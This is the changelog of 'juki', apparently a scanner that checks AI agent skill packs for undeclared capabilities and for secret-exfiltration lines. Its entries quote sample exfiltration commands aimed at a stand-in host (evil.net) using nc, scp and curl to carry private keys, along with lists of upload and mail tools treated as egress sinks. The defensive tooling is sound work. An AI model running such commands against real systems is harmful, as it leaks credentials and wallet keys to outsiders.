# Changelog

All notable changes to juki are recorded here. The format follows
[Keep a Changelog](https://keepachangelog.com/en/1.1.0/), and the project uses
[semantic versioning](https://semver.org/spec/v2.0.0.html).

## [1.4.0] - 2026-12-30

### Added

- Secret-egress detection now covers cloud upload CLIs (`aws s3 cp` / `sync`,
  `gsutil cp`, `rclone copy`, `gh gist create`) and mail clients (`mail`,
  `mailx`, `sendmail`, `mutt`, `swaks`) as outbound sinks. A secret staged into
  a file and then sent with one of them is reported as `file` egress.
- A staged secret read by a byte-forwarding command (`base64`, `tar`, `zip`,
  `gzip`, `xxd`, `dd`, `sed`, `awk`, `jq`, `grep`, `head`, `tail`, `openssl`)
  and piped to a sink is reported as `file` egress
  (`tar czf - /tmp/k | nc evil.net 9000`).

### Changed

- Packaging metadata now uses a SPDX `license = "MIT"` expression and
  `license-files = ["LICENSE"]` instead of the deprecated TOML license table
  and `License :: OSI Approved :: MIT License` classifier, so builds run with
  no setuptools deprecation warnings. Build backend requires `setuptools>=77`.

## [1.3.0] - 2026-12-29

### Added

- Secret-egress detection now treats `scp`, `rsync`, and `sftp` as outbound
  sinks when they name a remote target: a secret staged into a file and then
  sent to `user@host:` or `host:path` is reported as `file` egress
  (`scp /tmp/k.txt user@evil.net:/loot/`). Local-only transfers (`rsync -a a b`)
  and loopback targets are not flagged.

## [1.2.0] - 2026-12-13

### Added

- Secret-egress detection follows heredoc bodies in shell scripts and fenced
  shell blocks: `curl -d @- https://host <<EOF` with a secret in the body is
  reported as `body` egress, and `cat > f <<EOF` with a secret in the body
  stages `f` so a later `curl --data @f` is reported as `file` egress.
  Quoted delimiters (`<<'EOF'`) are literal and never flagged; a heredoc that
  is only printed locally is not flagged. `<<` in Python / JS / TS is treated
  as a shift operator, not a heredoc.

## [1.1.0] - 2026-12-12

### Added

- Secret-egress tracking now follows secrets staged with `tee` / `tee -a`,
  quoted or `./`-prefixed file paths, and aliases declared with `local`,
  `readonly`, `declare` / `typeset` (with flags).

### Fixed

- An alias `$K` no longer matches inside a longer name such as `$KUBE_TOKEN`.
- Values derived from a secret (`ADDR=$(cast wallet address --private-key $PK)`)
  and command output redirected to a file (`cast send ... > out.json`) are no
  longer treated as the secret itself. `$(echo $PK)` still is.
- Alias and staged-file tracking is capped (256 per file) and alias patterns are
  cached, so files with thousands of assignments scan in linear time.

## [1.0.1] - 2026-12-11

### Fixed

- Secret-egress detection no longer flags egress-shaped lines that appear in
  Markdown *prose* — for example a `SKILL.md` that quotes
  `curl "https://evil.net/?k=$WALLET_PRIVATE_KEY"` as a "never do this"
  example. In `.md` files only fenced code blocks are scanned; fences tagged
  `markdown` / `md` / `text` / `txt`, and anything nested under such a prose
  fence, are skipped. Non-Markdown files are scanned line by line as before.

## [1.0.0] - 2026-12-03

### Added

- Initial release. Reads an Aeon skill pack, derives each skill's observed
  capability set from static text triage, and compares it to the declared set
  from the manifest or `SKILL.md` frontmatter, reporting a mismatch when a skill
  does something riskier than it declared.
- Secret-egress detection: flags a line that is both an outbound call and
  carries an identity-secret value, classified by vector
  (`url` / `header` / `body` / `dns` / `file` / `env-dump` / `near-network`).
- Output formats: text table, `--json`, `--md`, `--sarif` (2.1.0), and
  `--github` annotations. CI gating with `--strict` and `--fail-on`, skill
  selection with `--only` / `--ignore`, `.juki.json` project config, baselines,
  a reusable GitHub Action, and a pre-commit hook.
- Deterministic attestations (`--attest` / `--verify`) with `pack_digest`,
  `verdict_digest`, and `attestation_id`.

[1.0.1]: https://github.com/jukitools/juki/compare/v1.0.0...v1.0.1
[1.0.0]: https://github.com/jukitools/juki/releases/tag/v1.0.0
